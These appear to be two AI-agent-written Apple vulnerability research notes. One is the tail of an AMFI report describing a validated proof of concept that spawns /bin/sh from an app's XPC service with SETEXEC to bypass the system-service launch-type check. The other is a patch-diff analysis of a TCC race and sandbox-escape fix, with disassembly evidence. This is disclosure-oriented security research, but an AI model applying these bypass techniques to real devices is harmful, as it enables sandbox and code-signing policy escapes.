- `xpcproxy` launch-type call `0x100002294`; `posix_spawnp` call `0x100000b3c`; console helper
  flags `0x4040` in `sub_1000062a0`.
- `sysdiagnosed` launch-type call `0x10003c7f0` (value 2).
- Entitlement map from `codesign -d --entitlements -` (§4).
- Session artifacts: `rootfs_posix_spawn_importers.txt`, `callers_posix_spawn_*.json`,
  `callers___posix_spawn_*.json`, `callers_launch_type.json` (all in
  `/private/var/folders/bf/.../opencode/amfi_reach/`).

---

## 9. Oracle attempt (app-embedded XPC service -> SETEXEC + SYSTEM_SERVICE)

> Section added after the reach map. Status at write time: **Mac-side validation
> PASSED; the on-device (iPhone 16e, 27.0) run is pending** (the orchestrator owns the
> heavy device build slot). Code: `amskiy/poc.m`, `amskiy/poc_xpc_client.m`,
> `amskiy/poc_xpc_service.m`, generator `amskiy/run.sh`.

### 9.1 Design

| Piece | Value |
|---|---|
| App | `com.example.calk1` (unchanged), `Poc.app` |
| Embedded XPC service | `com.example.calk1.xpc`, `PocXPC.xpc`, product type `com.apple.product-type.xpc-service`, embedded at `Contents/XPCServices` (wrapper, `dstSubfolderSpec = 16`) |
| App-side call | C `xpc_connection_create("com.example.calk1.xpc", NULL)` (NSXPCConnection's service initializers are unavailable on iOS) |
| Service entry | macOS: `xpc_main()` (validated). iOS: anonymous `xpc_connection_create(NULL, NULL)` listener + `dispatch_main()` (`xpc_main` and `xpc_connection_create_mach_service` are unavailable to third-party iOS code) |
| Service-side action | `posix_spawn("/bin/sh", ..., POSIX_SPAWN_SETEXEC)` with `posix_spawnattr_set_launch_type_np(attr, lt)` |
| Rounds | `lt = 0` control (SETEXEC plumbing/sandbox), then `lt = 1` (SYSTEM_SERVICE gate) on a fresh connection |
| Receipt | fd on `Documents/kread_amfi_132369.log` passed over XPC; the marker shell writes through it after SETEXEC |

Apple documentation used: XPC connections (`apple-docs://xpc/xpc-connections`),
`xpc_connection_create(_:_:)` (`apple-docs://xpc/xpc_connection_create(_:_:)`), and the
Xcode "XPC Service Base" template for the product type / `XPCService`->`ServiceType`
Info.plist shape.

### 9.2 Mac-side result (macOS 27.0, 26A5368g, Xcode 27.2)  — PROVEN

Command: `cd amskiy && ./run.sh macx` (builds app + service for macOS with the Apple
Development identity, runs the app binary directly). Receipt excerpt
(`amskiy/out/mac_xpc_receipt.log`, final run pids 81667/81681):

```
[svc] pid=81667 ppid=1 ... requested_lt=0
[svc] parent=/sbin/launchd
SETEXEC-LT0-RAN ... marker_ppid=1
[svc] pid=81681 ppid=1 ... requested_lt=1
[svc] parent=/sbin/launchd
SETEXEC-LT1-RAN ... marker_ppid=1
```

A/B against the kernel log (`/usr/bin/log show --predicate 'process == "kernel"'`):

| spawn | launch type | parent of spawner | result |
|---|---|---|---|
| app direct (`Poc`) | 1 | shell/launchd-parented app | **DENIED**: `AMFI: Only launchd can set the system service launch type (parent changed: 0)` + "disallowed launch type", failure proc = `Poc` |
| XPC service, plain spawn | 1 | **launchd** (`ppid=1`) | **DENIED**: same line, failure proc = `PocXPC` (the child `/bin/sh`'s parent is `PocXPC`, not init) |
| XPC service, `POSIX_SPAWN_SETEXEC` | 0 | launchd | **ALLOWED**: marker ran, `marker_ppid=1` |
| XPC service, `POSIX_SPAWN_SETEXEC` | 1 | launchd | **ALLOWED**: marker ran (`SETEXEC-LT1-RAN`), **no AMFI violation logged** |

Interpretation: this is the 27.0 allow rule exactly as modelled in §2: `check3` looks at the
*child's* parent being init/launchd, so only a spawn that preserves the process identity
(SETEXEC) passes; the launch type value 1 then goes through from a non-launchd caller. The
plain-spawn denial and the SETEXEC allow are the two halves of the bug on the same binary.

Practical note recorded in the code: a `SETEXEC` spawn that carries `dup2`/`close` file
actions fails with `EBADF` (`rc=9`) on macOS 27.0, while `SETEXEC` without file actions
succeeds; the service therefore dup2's the receipt onto 1/2 with plain syscalls first.

### 9.3 On-device run (iPhone 16e, iOS 27.0)  — READY, NOT YET RUN

```
cd amskiy && TEAM_ID=3X5K7V8H2L BUNDLE_ID=com.example.calk1 ./run.sh ios 00008140-00055CCA0A78801C -seconds 40
```

Outcomes, in the order the receipt distinguishes them:

| Receipt | Meaning |
|---|---|
| `SETEXEC-LT1-RAN` + `marker_ppid=1` | (a) AMFI allowed SYSTEM_SERVICE from the app's XPC service on 27.0 - reach CONFIRMED on device |
| `SETEXEC lt=1: rc=... errno=1 (Operation not permitted)` with `SETEXEC-LT0-RAN` present | (c) AMFI denied the launch type (sandbox allowed the control) |
| both rounds fail with EPERM, no marker | (b) the service's sandbox denies `process-exec` - the path is dead at the sandbox |
| no `[svc]` receipt at all | plumbing: the embedded service did not run on iOS (runtime entry point wrong) |

The iOS service entry point is the one unvalidated piece (macOS-only `xpc_main` cannot be
used); if the device run shows no receipt, the next step is to test the private
`xpc_listener_create` / `xpc_session_*` APIs that Apple's own iOS XPC services use
(e.g. `ReportCrashService.xpc` imports them).


---

## TCC_132413.md

# CVE-2026-132413 — TCC race → sandbox escape (27.2 → 27.3 fix-diff localization)

> **NOTICE — AI-GENERATED SECURITY RESEARCH.** Written by an autonomous agent; expect slop and
> re-verify every claim. All work is authorized research against the owner's own device and
> Apple's publicly shipped firmware, for coordinated disclosure. Every claim below cites a
> checkable artifact (function name, vmaddr, instruction, string). No PoC is included.

## Verdict

**CONFIRMED** at the fix-family level: the TCC authorization cache in `TCC.framework` was
re-keyed from *(service, subject credential)* to *(service, subject audit token, target audit
token)*, the target app's identity is now pinned into the indirect object as a 32-byte audit
token and revalidated at use, and a **generation counter** drops cache inserts whose
authorization changed underneath them ("`SET: dropped for %{public}s, generation moved`").
Both sides are receipted at instruction level (27.2 vulnerable path, 27.3 added check), and the
path is app-reachable through `TCCAccessRequest`. The exact race interleaving is **SHAPE**:
Apple's advisory does not name it and no on-device trigger was built.
The sandbox kext half (vnode-typed validation block, +5 functions) is **SHAPE** only.

## Advisory line

[iOS 27.3 / iPadOS 27.3 security content, 150141](https://support.apple.com/en-us/150141), section **TCC**:

> Impact: An app may be able to break out of its sandbox
> Description: A race condition was addressed with additional validation.
> CVE-2026-132413: Spencer Zach (@spenny381), Dragon Fruit Security (Davis Dai & ORAC落云 &
> Frank Du cooperative discovery), Taj C (@forcequitOS) and Johnny Franks (@0xjohnny), Huy
> Nguyen (@34306) of Calif.io

(Credits as printed by Apple; "Terminus" is not named in the advisory text itself.)

## Version oracles (iPhone17,5, 27.2 RC 24B115 → 27.3 24C65)

| Image | 27.2 | 27.3 | Carrier? |
| --- | --- | --- | --- |
| `/System/Library/PrivateFrameworks/TCC.framework/TCC` | 921.0.2.0.0 | 925.0.12.0.2 | **yes** |
| `/usr/lib/libsandbox.1.dylib` | 3051.40.81.0.0 | 3051.60.23.0.1 | no (49/49 functions identical) |
| `/usr/lib/system/libsystem_sandbox.dylib` | 3051.40.81.0.0 | 3051.60.23.0.1 | no (wrapper churn + 1 new export) |
| `com.apple.security.sandbox` (kernel) | 3051.40.81.0.0 | 3051.60.23.0.1 | shape (see SBX-A) |
| `TCCAuthorizationService.framework` | 921.0.2.0.0 | 925.0.12.0.2 | no (7 changed functions, no fix family) |

## Candidate table

| ID | Candidate fix | Vulnerable side (27.2) | Fixed side (27.3) | Grade |
| --- | --- | --- | --- | --- |
| TCC-A | Authorization cache key omits the target app | `_tcc_server_send_request_authorization` @ `0x1bb845138`; lookup @ `0x1bb8452d0` keyed by service + subject credential | @ `0x1bc381184`; indirect object threaded in; key = 64 B = subject AT + target AT (`_tcc_authorization_cache_indirect_auth_copy` @ `0x1bc38f1a8`) | **CONFIRMED** |
| TCC-B | Race: stale authorization stored after a concurrent change | no generation counter exists | `_tcc_authorization_cache_indirect_auth_set` @ `0x1bc38f3d0`: `ldr x8,[x20,#0x60]; cmp x8,x25; b.ne` → cold.1 "generation moved" | **CONFIRMED** |
| TCC-C | Target identity not validated (path/audit-token confusion) | indirect object is 0x48 B, encodes only an identifier | indirect object is 0x90 B, identity type + bundle path + target AT; getters refuse unless the type/marker match; credential AT only for real process credentials | **CONFIRMED** |
| SBX-A | vnode-based path validation in the sandbox kext | no vnode-typed block signature; no such functions | new block type `i40@?0^{vnode=}8r*16Q24^B32`, +5 functions incl. a 3-arg ID-equality validator chained from a rewritten policy function | **SHAPE** |
| TCC-D | `tccd` daemon itself | not examined | not examined | **UNMAPPED** (see negatives) |

---

## TCC-A — the authorization cache ignored the target identity

### Both-side receipt

**27.2 vulnerable path** — `_tcc_server_send_request_authorization` @ `0x1bb845138`
(pseudocode: `v10 = tcc_authorization_cache_copy_authorization(*(...+0x40), x1, x2)`):

```
0x1bb8452c0  ldr x8, [sp, #0x18]
0x1bb8452c4  ldr x0, [x8, #0x40]      ; authorization cache
0x1bb8452c8  mov x1, x21              ; service
0x1bb8452cc  mov x2, x23              ; subject credential   <-- only two key components
0x1bb8452d0  bl  tcc_authorization_cache_copy_authorization   ; 0x1bb844f04
```

`tcc_authorization_cache_copy_authorization` @ `0x1bb844f04` is a two-level dictionary walk:
`sub_1c01129f0(x0[9], x1)` (service) then `sub_1c01129f0(v1, x2)` (credential), logging
`"GET: (%s, %@) -> %@"` @ `0x1bb85cef0`. Nothing about the target of the request is in the key.

The indirect object never even reaches the sender in 27.2. In
`_tcc_server_message_request_authorization_with_indirect_object` @ `0x1bb845804`:

```
0x1bb845920  mov x1, x22
0x1bb845924  mov x2, x21
0x1bb845928  mov x3, x24
0x1bb84592c  mov x4, x20              ; message options
0x1bb845930  mov x5, x19
0x1bb845934  bl  _tcc_server_send_request_authorization   ; 6 args, x4 = options, no indirect object
```

The indirect object is only encoded into the IPC dictionary (`tcc_object_encode_to_dictionary(x4, v6)`
under `TCC_MSG_REQUEST_AUTHORIZATION_INDIRECT_OBJECT_CREDENTIAL_DICTIONARY_KEY`), so the local
cache decision is made without the target.

**27.3 fixed path**:

```
0x1bc381a84  mov x2, x22
0x1bc381a88  mov x3, x21
0x1bc381a8c  mov x4, x25              ; indirect object  <-- new 7th argument
0x1bc381a90  mov x5, x20
0x1bc381a94  mov x6, x19
0x1bc381a98  bl  _tcc_server_send_request_authorization   ; 0x1bc381184
```

Inside the sender @ `0x1bc381184`:

```
0x1bc381330  bl  _tcc_authorization_cache_indirect_auth_get_generation  ; 0x1bc38f398
0x1bc381358  bl  _tcc_authorization_cache_indirect_auth_copy            ; 0x1bc38f1a8
0x1bc38136c  bl  _tcc_service_get_indirect_auth_cache_max_size          ; 0x1bc390398
0x1bc381388  bl  _tcc_credential_get_audit_token                        ; 0x1bc38fd10
0x1bc381398  bl  _tcc_indirect_object_get_target_app_audit_token       ; 0x1bc387304
```

And the new lookup hashes **64 bytes = two audit tokens**
(`_tcc_authorization_cache_indirect_auth_copy` @ `0x1bc38f1a8`):

```
0x1bc38f428  ldp q0, q1, [x24]        ; subject audit token (from the credential)
0x1bc38f42c  stp q0, q1, [sp]
0x1bc38f430  ldp q0, q1, [x23]        ; target app audit token (from the indirect object)
0x1bc38f434  stp q0, q1, [sp, #0x20]
0x1bc38f44c  mov w2, #0x40            ; hash 0x40 bytes
0x1bc38f450  bl  sub_1c00e00f0
```

The hit/miss log reads the pid field at `+0x14` of each 32-byte value
(`"GET: (%{public}s, subject pid %d, target pid %d) -> %{public}s"` @ `0x1bc39abdf`), which
confirms both key halves are `audit_token_t` (pid at offset 0x14).

### Reachability

`TCCAccessRequest` / `tcc_authorization_check_audit_token_with_indirect_object` is the public
TCC client path (this function is byte-identical in logic between builds, only addresses
shifted). The indirect-object constructors are exported from `TCC.framework`, and 27.3 adds
`_tcc_indirect_object_create_with_private_folder_path`, `..._target_app_bundle_identifier` and
`..._target_app_audit_token`. Any sandboxed app can issue such a request; the grant is what
hands out the sandbox extension, matching "break out of its sandbox".

### Grade

**CONFIRMED** — both-side instruction-level receipts; the key change is explicit. Not
**PROVEN**: no on-device A/B trigger was built in this pass.

---

## TCC-B — generation counter on cache insert (the race half)

### Both-side receipt

27.2: no generation field exists; the cache object is `0x70` bytes
(`tcc_authorization_cache_create` @ `0x1bb842ae8`, `tcc_authorization_cache_alloc(0x70, ...)`)
and the set path has no compare-before-store.

27.3: cache object is `0x88` bytes and gains a second service dictionary
(`kTCCIndirectAuthCacheServiceValueCallBacks`). The insert
`_tcc_authorization_cache_indirect_auth_set` @ `0x1bc38f3d0`:

```
0x1bc38f46c  ldr x8, [x20, #0x60]     ; current generation (read under lock)
0x1bc38f470  cmp x8, x25              ; vs generation captured at request time
0x1bc38f474  b.ne 0x1bc38f4f0         ; mismatch -> drop, do not insert
```

The mismatch branch logs through `_tcc_authorization_cache_indirect_auth_set.cold.1`
@ `0x1bc39563c` (site `0x1bc395670`) referencing
`"SET: dropped for %{public}s, generation moved"` @ `0x1bc39ad2f`, and the generation itself is
read under the cache lock by `_tcc_authorization_cache_indirect_auth_get_generation`
@ `0x1bc38f398` (`sub_1c00e3050(x0 + 0x50)` / `ldr x1, [x0, #0x60]` / `sub_1c00e3060`).

This is exactly "a race condition was addressed with additional validation": a decision
computed against generation *N* cannot be stored after the authorization changed to *N+1*.

### Grade

**CONFIRMED** for the mechanism; **SHAPE** for the precise interleaving an attacker would use.

---

## TCC-C — identity validation on the indirect object and credential

### Both-side receipt

27.2 (`_tcc_indirect_object_create_with_data_container_path` @ `0x1bb84aec8`):

```
tcc_indirect_object_alloc(0x48, ...)
*(u64*)(v1 + 0x38) = copy(x0);   // identifier only
*(u64*)(v1 + 0x40) = 0x66;
```

`_tcc_indirect_object_dispose` @ `0x1bb84af64` releases `x0[7]` (one field) and zeroes it.
`_tcc_indirect_object_encode_to_dictionary` @ `0x1bb84af90` writes exactly one key,
`fine_grained_object_identifier`.

27.3 (same constructors, now `0x90` bytes):

```
_tcc_indirect_object_create_with_target_app_audit_token @ 0x1bc387264
    tcc_indirect_object_alloc(0x90, ...)
    *(u64*)(v1 + 0x38) = 0;
    *(u64*)(v1 + 0x40) = 0x68;          // identity type
    *(u128*)(v1 + 0x48) = x0[0];        // 32-byte target audit token
    *(u128*)(v1 + 0x58) = x0[1];
    *(u8*)(v1 + 0x68)  = 1;             // "AT present" marker

_tcc_indirect_object_get_target_app_audit_token @ 0x1bc387304
    if (*(u64*)(x0 + 0x40) != 0x68 || x0[0x68] != 1) return 0;   // refuse mismatched identity
    copy 32 bytes from x0 + 0x48

_tcc_credential_get_audit_token @ 0x1bc38fd10
    if (x0[7] != 1 || x0[0xc] != 0) return 0;   // real process credential, not assumed identity
    copy 32 bytes from x0 + 0x40
```

`encode_to_dictionary` @ `0x1bc387428` now also emits `fine_grained_object_identifier_type` and
the bundle path when the identity type demands it. New constructors in 27.3:
`..._with_private_folder_path` @ `0x1bc3871d4` (type 0x67) and
`..._with_target_app_audit_token` @ `0x1bc387264` (type 0x68).

### Meaning

The target's identity is captured once (from the private-folder path or an audit token) and
stored as an audit token with an explicit identity type; later use revalidates the type and the
marker, and the audit token of the *subject* is only trusted when the credential is a genuine
process credential (`x0[7]==1`) with no assumed identity (`x0[0xc]==0`). A path that changes
after resolution cannot silently change the target, because the resolved identity is what is
cached and compared.

### Grade

**CONFIRMED** (both-side, instruction level). Path-swap TOCTOU is **SHAPE**.

---

## SBX-A — sandbox kext: vnode-typed validation block (SHAPE)

The sandbox kext moved 3051.40.81.0.0 → 3051.60.23.0.1 in the same window
(`__TEXT_EXEC.__text` `0x39aac` → `0x39ff8`, functions 658 → 661).

* **Only new human-readable C string** in the kext diff:
  `"i40@?0^{vnode=}8r*16Q24^B32"` @ `0xfffffff007d6a776` (27.3 only). Decoded as a block
  signature: `int (^)(vnode *, const char *, uint64_t, char *)` — a vnode + path + flags +
  out-string decision callback. No static xref was found (the reference is through a block
  descriptor, which the partial reference index does not cover), so the call site is **not**
  pinned.
* **5 added functions**, one of which is a validation helper:
  `sub_fffffff00a9794f4(x0,x1,x2)` rejects any NULL, requires
  `sub_fffffff00a9b11e8(x0) == x2`, then requires `sub_fffffff00a9b0d08(x0,x1,x2) == 0`.
  It is called twice from `sub_fffffff00a9792ac`, which in turn is called from
  `sub_fffffff00a9a932c`.
* `sub_fffffff00a9a932c` (27.3) is the changed counterpart of `sub_fffffff00a9687fc` (27.2),
  similarity 752. Its 27.3 version gains the call to `sub_fffffff00a9792ac` and a branch on the
  `com.apple.private.security.sandbox-reference` entitlement @ `0xfffffff007d6b819`.

No kext refusal string, no TCC-named symbol and no attribution to this CVE can be established
from the kext alone; the version bump could belong to the TCC fix (sandbox is the enforcer) or
to a separate unlisted sandbox change. **Grade: SHAPE.**

---

## Honest negatives (with checked surface)

* **`tccd` daemon itself: UNMAPPED.** The extracted SystemOS dyld cache contains 5649 images
  and **zero** `/usr/libexec/*` entries, so `tccd` is not in it. The filesystem DMG in both
  IPSWs is AEA-encrypted (`141-10228-212.dmg.aea`, `141-10961-235.dmg.aea` in 27.2) and no key
  is available; the daemon may also live in an AppOS cryptex cache that `ipsw extract --dyld`
  did not produce. Everything above is therefore the TCC *framework* client/server library, not
  the daemon.
* **`libsandbox.1.dylib`**: 49 matched / 49 identical / 0 changed. Not the carrier.
* **`libsystem_sandbox.dylib`**: 17 changed wrappers (all thin `sandbox_check*` syscall
  wrappers, size churn) + 1 added export `_sandbox_is_root_of_storage_class_requiring_approval`.
  No validation logic added at the client library layer.
* **`TCCAuthorizationService.framework`**: 552 matched, 7 changed, 0 added. No fix family.
* **`__TEXT.__cstring` of the sandbox kext**: exactly one added string (the block signature)
  and one changed numeric table string
  (`"2111…22222"` → `"2111…222222"`, one extra digit). The table delta is data, not interpreted.
* **No TCC-specific string** appears in the sandbox kext (checked `tcc`, `TCC`, `audit`,
  `vnode` over the full string list).

## Method / artifacts

* Kernelcaches: 27.2 `<firmware>/24B115__iPhone17,5/kernelcache.release.v59.decompressed`;
  27.3 `/private/var/.../opencode/ios273/24C65__iPhone17,5/kernelcache.release.iPhone17,5`.
  Kexts carved with `ipsw kernel extract <kc> com.apple.security.sandbox -o …`.
* Userspace: 27.2 cache `<firmware>/24B115__iPhone17,5/dyld_shared_cache_arm64e*`;
  27.3 cache extracted from `iPhone17,5_27.3_24C65_Restore.ipsw` with
  `ipsw extract --dyld --dyld-arch arm64e`. Images pulled with
  `ipsw dyld info <dsc> --dylibs | grep -Ei 'tcc|sandbox'` and
  `ipsw dyld extract <dsc> <full path> -o …`.
* Diffs, pseudocode and instruction receipts: `zword diff`, `zword decompile`,
  `zword instructions-at`, `zword find-string` (own `--store`), zword 0.2.2.
* TCC binary IDs: 27.2 `52e85d29…6c25d`; 27.3 `55be80ad…541e`.

## What is not claimed

No exploit, no PoC, no claim that the race is trivially winnable. The report localizes the
admitted fix (TCC cache key + identity validation + generation check) and grades what is not
provable from the binaries alone (the exact race window, and the sandbox-kext half).
